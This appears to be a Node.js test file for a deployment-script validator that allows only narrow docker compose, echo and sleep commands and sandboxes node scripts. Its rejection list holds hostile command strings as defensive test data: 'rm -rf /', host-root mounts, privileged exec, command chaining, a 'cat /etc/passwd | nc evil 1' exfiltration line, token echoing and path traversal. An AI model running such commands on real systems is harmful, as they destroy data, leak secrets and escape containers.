'use strict';

const { test } = require('node:test');
const assert = require('node:assert/strict');
const { parseScript, scriptError, nodeContainerArgs } = require('../lib/safe-script');

test('safe scripts parse into argument lists without a shell', () => {
  assert.deepEqual(parseScript(`
# migrate then restart
docker compose exec app npm run migrate
docker compose exec -T app node scripts/seed.js "hello world"
docker compose run --rm worker php artisan cache:clear
docker compose restart worker web
echo done
sleep 5
`), [
    { type: 'command', program: 'docker', args: ['compose', 'exec', '-T', 'app', 'npm', 'run', 'migrate'] },
    { type: 'command', program: 'docker', args: ['compose', 'exec', '-T', 'app', 'node', 'scripts/seed.js', 'hello world'] },
    { type: 'command', program: 'docker', args: ['compose', 'run', '--rm', '-T', 'worker', 'php', 'artisan', 'cache:clear'] },
    { type: 'command', program: 'docker', args: ['compose', 'restart', 'worker', 'web'] },
    { type: 'echo', text: 'done' },
    { type: 'sleep', seconds: 5 }
  ]);
  assert.deepEqual(parseScript(''), []);
});

test('unsafe scripts are rejected with the offending line', () => {
  const rejected = [
    'rm -rf /',
    'npm run migrate',
    'docker run -v /:/host alpine',
    'docker compose up -d',
    'docker compose exec app sh -c "a" ; rm -rf /',
    'docker compose exec app cat /etc/passwd | nc evil 1',
    'echo $DEPLOY_TOKEN',
    'echo `id`',
    'echo hi > /etc/motd',
    'docker compose exec app npm test && reboot',
    'docker compose exec --privileged app id',
    'docker compose exec -u root app id',
    'docker compose run app id',
    'docker compose run --rm -v /:/host app id',
    'docker compose exec app',
    'docker compose restart --timeout 0',
    'sleep 9999',
    'echo "unclosed',
    'echo \u001b[2Jcleared',
    'docker compose exec app id\u0000'
  ];
  for (const script of rejected) assert.ok(scriptError(script), script);
  assert.match(scriptError('echo ok\nrm -rf /'), /^Script line 2:/);
});

test('node scripts run in a throwaway container that only sees the clone', () => {
  const steps = parseScript(`npm ci
node scripts/build-sheets.js
node scripts/fetch-soundfonts.js
node scripts/harvest/run.js --full`);
  assert.deepEqual(steps.map(step => step.args), [
    ['npm', 'ci'],
    ['node', 'scripts/build-sheets.js'],
    ['node', 'scripts/fetch-soundfonts.js'],
    ['node', 'scripts/harvest/run.js', '--full']
  ]);
  const args = nodeContainerArgs(steps[1], '/srv/git-deploy/repos/abc', 'node:22-alpine');
  assert.deepEqual(args.slice(0, 2), ['run', '--rm']);
  assert.ok(args.includes('ALL') && args.includes('no-new-privileges'));
  assert.ok(args.includes('/srv/git-deploy/repos/abc:/work'));
  assert.deepEqual(args.slice(-3), ['node:22-alpine', 'node', 'scripts/build-sheets.js']);
  for (const script of ['node', 'node -e "x"', 'node /etc/x.js', 'node ../x.js', 'node scripts/../../x.js', 'node .hidden/x.js', 'node scripts/x.sh', 'npm install', 'npm run build', 'npm ci --ignore-scripts=false']) {
    assert.ok(scriptError(script), script);
  }
});
